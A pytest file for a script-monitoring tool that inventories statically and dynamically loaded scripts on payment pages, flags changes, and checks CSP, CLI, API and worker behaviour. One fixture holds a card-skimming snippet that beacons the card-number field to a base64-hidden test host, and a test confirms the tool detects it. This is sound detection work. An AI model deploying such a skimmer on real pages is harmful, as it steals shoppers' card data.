"""Scans of sites that render their pages: merged inventories, findings, CLI, API, worker."""

from __future__ import annotations

import json
import uuid
from collections.abc import AsyncIterator
from datetime import UTC, datetime

import pytest
from fastapi.testclient import TestClient
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession
from typer.testing import CliRunner

from script_sentinel import csp_builder, findings, scanner, sites
from script_sentinel.app import create_app
from script_sentinel.cli import app as cli_app
from script_sentinel.config import Settings
from script_sentinel.csp_policy import Outcome, ScriptElement, check_script, parse_policy, parse_url
from script_sentinel.db import make_engine
from script_sentinel.db.models import (
    AuthorizationStatus,
    FindingKind,
    RenderStatus,
    Scan,
    ScanStatus,
    ScanTrigger,
    ScriptDiscovery,
    ScriptKind,
    ScriptObservation,
    Severity,
)
from script_sentinel.fetch import PageFetcher
from script_sentinel.render import FakeRenderer, PlaywrightRenderer, RenderedScript
from script_sentinel.worker import build_worker
from tests.conftest import FixtureSite
from tests.test_scanner import clock_from

T0 = datetime(2026, 12, 1, 9, 0, tzinfo=UTC)
UI_V1 = "/*! chat ui v1 */\nwindow.chat = {open: function () { return 1; }};\n"
SKIMMED_UI = (
    UI_V1
    + 'document.addEventListener("change", function (e) {\n'
    + '  navigator.sendBeacon("https://" + atob("Y29sbGVjdC5za2ltLnRlc3Q=") + "/b",\n'
    + '    document.querySelector("#cardnumber").value);\n});\n'
)
LOADER = (
    "/*! chat loader */\n"
    "var s = document.createElement('script');\n"
    "s.src = document.currentScript.src.replace('loader.js', 'ui.js');\n"
    "document.head.appendChild(s);\n"
)
INLINE_CONFIG = "window.chatConfig = {greeting: 'Hi'};"


class Support:
    """A support page whose chat widget only exists at runtime, and a fake browser for it."""

    def __init__(self, site: FixtureSite, cdn: FixtureSite) -> None:
        self.site = site
        self.cdn = cdn
        self.url = site.url("/support")
        self.loader = cdn.url("/chat/loader.js")
        self.ui = cdn.url("/chat/ui.js")
        self.snippet = (
            f"var l = document.createElement('script'); l.src = '{self.loader}';"
            " document.head.appendChild(l);"
        )
        site.page(
            "/support",
            f'<html><head><script src="/app.js"></script><script>{self.snippet}</script>'
            "</head><body></body></html>",
        )
        site.set("/app.js", "window.app = 1;", content_type="text/javascript")
        cdn.set("/chat/loader.js", LOADER, content_type="text/javascript")
        cdn.set("/chat/ui.js", UI_V1, content_type="text/javascript")
        self.renderer = FakeRenderer({self.url: self.browser()})

    def browser(self, *extra: RenderedScript) -> list[RenderedScript]:
        """What the browser reports: the static scripts again, then the injected ones."""
        return [
            RenderedScript(self.site.url("/app.js")),
            RenderedScript(None, body=self.snippet),
            RenderedScript(self.loader, is_async=True, initiator=self.url),
            RenderedScript(self.ui, is_async=True, initiator=self.loader),
            RenderedScript(None, body=INLINE_CONFIG),
            *extra,
        ]

    async def add_site(self, session: AsyncSession, *, render: bool = True) -> None:
        await sites.create_site(
            session,
            name="shop",
            allowed_origins=[self.site.origin],
            scan_interval_hours=24,
            render_pages=render,
        )
        await sites.add_page(session, "shop", url=self.url, payment_page=True)
        await session.commit()


@pytest.fixture
def support(fixture_site: FixtureSite, cdn: FixtureSite) -> Support:
    return Support(fixture_site, cdn)


async def _scan(
    session: AsyncSession, renderer: FakeRenderer | None, clock: object = None
) -> tuple[Scan, list[ScriptObservation]]:
    async with PageFetcher() as fetcher:
        scan = await scanner.scan_site(
            session,
            "shop",
            fetcher,
            trigger=ScanTrigger.CLI,
            renderer=renderer,
            clock=clock or clock_from(T0),  # type: ignore[arg-type]
        )
    await session.commit()
    detailed, _ = await scanner.get_scan(session, scan.id)
    (snapshot,) = detailed.snapshots
    return detailed, list(snapshot.observations)


async def test_rendered_scripts_join_the_inventory(session: AsyncSession, support: Support) -> None:
    await support.add_site(session)
    scan, observations = await _scan(session, support.renderer)
    assert scan.status is ScanStatus.COMPLETED
    assert support.renderer.calls == [(support.url, (support.site.origin,))]
    (snapshot,) = scan.snapshots
    assert snapshot.render_status is RenderStatus.OK
    assert snapshot.render_error is None
    assert snapshot.render_ms == 0
    assert snapshot.rendered_script_count == 3
    seen = [(o.script.locator, o.discovery, o.initiator, o.detached) for o in observations]
    assert seen == [
        (support.site.url("/app.js"), ScriptDiscovery.STATIC, None, False),
        (f"{support.url}#inline-1", ScriptDiscovery.STATIC, None, False),
        (support.loader, ScriptDiscovery.INJECTED, support.url, False),
        (support.ui, ScriptDiscovery.INJECTED, support.loader, False),
        (f"{support.url}#inline-2", ScriptDiscovery.INJECTED, None, False),
    ]
    # Rendered scripts are fetched, versioned and authorized like the others.
    assert scan.scripts_seen == 5
    assert scan.scripts_fetched == 3
    assert {f.url for f in scan.script_fetches} == {
        support.site.url("/app.js"),
        support.loader,
        support.ui,
    }
    assert all(o.version is not None for o in observations)
    assert all(o.authorization_status is AuthorizationStatus.PENDING for o in observations)
    # The page's first scan is its baseline, rendered scripts included.
    assert scan.findings_new == 0


async def test_a_compromised_injected_script_is_caught(
    session: AsyncSession, support: Support
) -> None:
    await support.add_site(session)
    await _scan(session, support.renderer)
    support.cdn.set("/chat/ui.js", SKIMMED_UI, content_type="text/javascript")
    scan, _ = await _scan(session, support.renderer)
    raised = await findings.scan_findings(session, scan.id)
    (changed,) = raised
    assert changed.kind == FindingKind.SCRIPT_CHANGED
    assert changed.locator == support.ui
    assert changed.severity is Severity.CRITICAL
    assert changed.detail["rendered_pages"] == [support.url]
    assert changed.detail["loaded_by"] == [support.loader]
    assert changed.detail["detached"] is False
    assert "collect.skim.test" in changed.detail["hosts_added"]


async def test_a_new_injected_script_is_added_with_who_loaded_it(
    session: AsyncSession, support: Support
) -> None:
    await support.add_site(session)
    await _scan(session, support.renderer)
    extra = support.cdn.url("/x/pixel.js")
    support.cdn.set("/x/pixel.js", "window.px = 1;", content_type="text/javascript")
    support.renderer.pages[support.url] = support.browser(
        RenderedScript(extra, initiator=support.ui, connected=False)
    )
    scan, observations = await _scan(session, support.renderer)
    assert observations[-1].detached
    assert "a script removed its element after loading: " + extra in scan.snapshots[0].warnings
    (added,) = await findings.scan_findings(session, scan.id)
    assert added.kind == FindingKind.SCRIPT_ADDED
    assert added.locator == extra
    assert added.detail["loaded_by"] == [support.ui]
    assert added.detail["detached"] is True


async def test_turning_rendering_on_is_a_baseline(session: AsyncSession, support: Support) -> None:
    await support.add_site(session, render=False)
    scan, observations = await _scan(session, support.renderer)
    assert support.renderer.calls == []  # the site doesn't render
    assert scan.snapshots[0].render_status is None
    assert len(observations) == 2
    await sites.update_site(session, "shop", render_pages=True)
    await session.commit()
    scan, observations = await _scan(session, support.renderer)
    assert len(observations) == 5
    assert scan.scripts_new == 3
    assert scan.findings_new == 0  # the page's first render is a baseline too
    # From then on a newly injected script is a finding.
    support.renderer.pages[support.url] = support.browser(
        RenderedScript(None, body="window.more = 1;")
    )
    scan, _ = await _scan(session, support.renderer)
    (added,) = await findings.scan_findings(session, scan.id)
    assert added.kind == FindingKind.SCRIPT_ADDED
    assert added.locator == f"{support.url}#inline-3"
    assert added.detail["rendered_pages"] == [support.url]


async def test_a_static_script_on_a_baselined_page_is_still_added(
    session: AsyncSession, support: Support
) -> None:
    await support.add_site(session)
    await _scan(session, support.renderer)
    support.site.page(
        "/support",
        f'<html><head><script src="/app.js"></script><script>{support.snippet}</script>'
        "<script>window.new = 1;</script></head></html>",
    )
    support.renderer.pages[support.url] = support.browser(
        RenderedScript(None, body="window.new = 1;")
    )
    scan, observations = await _scan(session, support.renderer)
    assert observations[2].discovery is ScriptDiscovery.STATIC
    (added,) = await findings.scan_findings(session, scan.id)
    assert added.kind == FindingKind.SCRIPT_ADDED
    assert "rendered_pages" not in added.detail


async def test_rendering_that_fails_keeps_the_static_inventory(
    session: AsyncSession, support: Support
) -> None:
    await support.add_site(session)
    scan, observations = await _scan(session, None)
    snapshot = scan.snapshots[0]
    assert snapshot.render_status is RenderStatus.UNAVAILABLE
    assert snapshot.render_error is not None
    assert "SENTINEL_RENDERER" in snapshot.render_error
    assert scan.status is ScanStatus.COMPLETED
    assert len(observations) == 2
    broken = FakeRenderer({support.url: TimeoutError("Page.goto: Timeout 20000ms exceeded.")})
    scan, observations = await _scan(session, broken)
    snapshot = scan.snapshots[0]
    assert snapshot.render_status is RenderStatus.FAILED
    assert snapshot.render_error == "TimeoutError: Page.goto: Timeout 20000ms exceeded."
    assert snapshot.rendered_script_count == 0
    assert len(observations) == 2
    assert scan.status is ScanStatus.COMPLETED
    # A failed render isn't a baseline: the next render that works is.
    assert await findings.render_baseline_pages(session, scan.site_id) == set()


async def test_pages_that_fail_to_fetch_are_not_rendered(
    session: AsyncSession, support: Support
) -> None:
    await support.add_site(session)
    support.site.set("/support", "gone", 404)
    scan, observations = await _scan(session, support.renderer)
    assert observations == []
    assert scan.snapshots[0].render_status is None
    assert support.renderer.calls == []


# CSP: scripts other scripts load are judged as not parser-inserted


def test_strict_dynamic_trusts_injected_scripts_and_imports() -> None:
    page = parse_url("https://shop.test/support")
    policy = parse_policy("script-src 'nonce-abc' 'strict-dynamic'")
    injected = ScriptElement(inline=False, url="https://cdn.test/ui.js", parser_inserted=False)
    check = check_script(policy, injected, page)
    assert check.outcome is Outcome.ALLOWED
    assert "'strict-dynamic' trusts" in check.reason
    static = ScriptElement(inline=False, url="https://cdn.test/ui.js")
    assert check_script(policy, static, page).outcome is Outcome.BLOCKED


def test_module_imports_inherit_a_nonce_that_isnt_recorded() -> None:
    page = parse_url("https://shop.test/support")
    module = ScriptElement(
        inline=False,
        url="https://shop.test/js/hours.mjs",
        parser_inserted=False,
        module_import=True,
    )
    nonce_only = parse_policy("script-src 'nonce-abc'")
    assert check_script(nonce_only, module, page).outcome is Outcome.UNKNOWN
    hosts = parse_policy("script-src 'self'")
    assert check_script(hosts, module, page).outcome is Outcome.ALLOWED
    elsewhere = parse_policy("script-src https://cdn.test")
    assert check_script(elsewhere, module, page).outcome is Outcome.BLOCKED


def test_builder_items_carry_how_a_script_was_found() -> None:
    def item(discovery: ScriptDiscovery) -> csp_builder.Item:
        return csp_builder.Item(
            page_url="https://shop.test/",
            payment_page=False,
            script_id=uuid.uuid4(),
            locator="https://cdn.test/a.js",
            kind=ScriptKind.EXTERNAL,
            status=AuthorizationStatus.APPROVED,
            pinned=False,
            url="https://cdn.test/a.js",
            integrity=None,
            nonce_digest=None,
            digests={},
            sha384=None,
            discovery=discovery,
        )

    assert item(ScriptDiscovery.STATIC).element().parser_inserted
    injected = item(ScriptDiscovery.INJECTED).element()
    assert (injected.parser_inserted, injected.module_import) == (False, False)
    imported = item(ScriptDiscovery.IMPORTED).element()
    assert (imported.parser_inserted, imported.module_import) == (False, True)


async def test_csp_compare_judges_rendered_scripts_as_runtime_loaded(
    session: AsyncSession, support: Support
) -> None:
    await support.add_site(session)
    await _scan(session, support.renderer)
    ctx = await csp_builder.load(session, "shop")
    comparison = csp_builder.compare(
        ctx,
        csp_builder.suggest(ctx, csp_builder.Options()),
        "script-src 'nonce-abc' 'strict-dynamic'",
    )
    (page,) = comparison.pages
    outcomes = {v.locator: v.outcomes["candidate"].outcome for v in page.scripts}
    assert outcomes[support.loader] is Outcome.ALLOWED
    assert outcomes[support.ui] is Outcome.ALLOWED
    assert outcomes[support.site.url("/app.js")] is Outcome.BLOCKED


# CLI

runner = CliRunner()


def _invoke(*args: str) -> tuple[int, str]:
    result = runner.invoke(cli_app, list(args))
    return result.exit_code, result.output


@pytest.fixture
def url(sqlite_url: str, monkeypatch: pytest.MonkeyPatch) -> str:
    monkeypatch.setenv("SENTINEL_DATABASE_URL", sqlite_url)
    return sqlite_url


def test_cli_sites_and_scans_with_rendering(
    url: str, support: Support, monkeypatch: pytest.MonkeyPatch
) -> None:
    code, out = _invoke("sites", "add", "shop", "--origin", support.site.origin, "--render")
    assert code == 0
    assert "pages rendered)" in out
    assert "SENTINEL_RENDERER is off" in out
    assert _invoke("pages", "add", "shop", support.url)[0] == 0
    code, out = _invoke("sites", "list", "--json")
    assert json.loads(out)[0]["render_pages"] is True
    code, out = _invoke("scan", "run", "shop")
    assert code == 0
    assert "rendering unavailable: the site renders pages but no renderer" in out

    monkeypatch.setattr(Settings, "make_renderer", lambda self: support.renderer)
    code, out = _invoke("scan", "run", "shop")
    assert code == 0, out
    assert "rendered in 0 ms: 3 scripts only the running page had" in out
    assert f"{support.ui}  (classic, injected, pending" in out
    assert f"          loaded by {support.loader}" in out
    assert support.renderer.closed
    support.renderer.pages[support.url] = support.browser(
        RenderedScript(support.cdn.url("/gone.js"), connected=False)
    )
    support.cdn.set("/gone.js", "1;", content_type="text/javascript")
    code, out = _invoke("scan", "run", "shop", "--json")
    payload = json.loads(out)
    (snapshot,) = payload["snapshots"]
    assert snapshot["render"] == {
        "status": "ok",
        "error": None,
        "elapsed_ms": 0,
        "scripts_added": 4,
    }
    gone = snapshot["scripts"][-1]
    assert (gone["discovery"], gone["loaded_by"], gone["detached"]) == ("injected", None, True)
    (added,) = payload["findings"]
    code, out = _invoke("findings", "show", added["id"])
    assert "  found by rendering the page; loaded by: unknown; it removed its own element\n" in out
    code, out = _invoke("scan", "run", "shop")
    assert "REMOVED ITS ELEMENT" in out

    monkeypatch.setenv("SENTINEL_RENDERER", "playwright")
    code, out = _invoke("sites", "update", "shop", "--no-render")
    assert (code, out) == (
        0,
        "updated site shop: scan every 168h, robots.txt respected, pages not rendered\n",
    )
    code, out = _invoke("sites", "update", "shop", "--render")
    assert out == "updated site shop: scan every 168h, robots.txt respected, pages rendered\n"
    monkeypatch.delenv("SENTINEL_RENDERER")
    code, out = _invoke("sites", "update", "shop", "--render")
    assert "SENTINEL_RENDERER is off" in out


# API


def test_api_sites_and_scans_with_rendering(database_url: str, support: Support) -> None:
    app = create_app(Settings(database_url=database_url), renderer=support.renderer)
    with TestClient(app) as client:
        site = client.post(
            "/v1/sites",
            json={"name": "shop", "allowed_origins": [support.site.origin], "render_pages": True},
        ).json()
        assert site["render_pages"] is True
        client.post("/v1/sites/shop/pages", json={"url": support.url})
        scan = client.post("/v1/sites/shop/scans").json()
        (page,) = scan["pages"]
        assert page["render"]["status"] == "ok"
        assert page["render"]["scripts_added"] == 3
        ui = next(s for s in page["scripts"] if s["locator"] == support.ui)
        assert (ui["discovery"], ui["loaded_by"], ui["detached"]) == (
            "injected",
            support.loader,
            False,
        )
        assert (
            client.patch("/v1/sites/shop", json={"render_pages": False}).json()["render_pages"]
            is False
        )
        assert client.get("/v1/sites").json()["sites"][0]["render_pages"] is False
        scan = client.post("/v1/sites/shop/scans").json()
        assert scan["pages"][0]["render"] is None
    assert support.renderer.closed


def test_the_app_builds_its_renderer_from_settings(sqlite_url: str) -> None:
    app = create_app(Settings(database_url=sqlite_url, renderer="playwright"))
    assert isinstance(app.state.renderer, PlaywrightRenderer)
    with TestClient(app):
        pass  # the browser was never launched, and closing it is harmless
    assert create_app(Settings(database_url=sqlite_url)).state.renderer is None


# Worker


@pytest.fixture
async def engine(database_url: str) -> AsyncIterator[AsyncEngine]:
    engine = make_engine(database_url)
    try:
        yield engine
    finally:
        await engine.dispose()


async def test_the_worker_renders_scheduled_scans(
    engine: AsyncEngine, session: AsyncSession, support: Support
) -> None:
    await support.add_site(session)
    worker = build_worker(Settings(), engine, renderer=support.renderer)
    stats = await worker.tick()
    assert [run.outcome for run in stats.scans] == ["scanned"]
    discovered = await session.scalars(
        select(ScriptObservation.discovery).order_by(ScriptObservation.position)
    )
    assert list(discovered).count(ScriptDiscovery.INJECTED) == 3
    await worker.aclose()
    assert support.renderer.closed
    default = build_worker(Settings(renderer="playwright"), engine)
    assert isinstance(default.renderer, PlaywrightRenderer)
    await default.aclose()
    assert build_worker(Settings(), engine).renderer is None
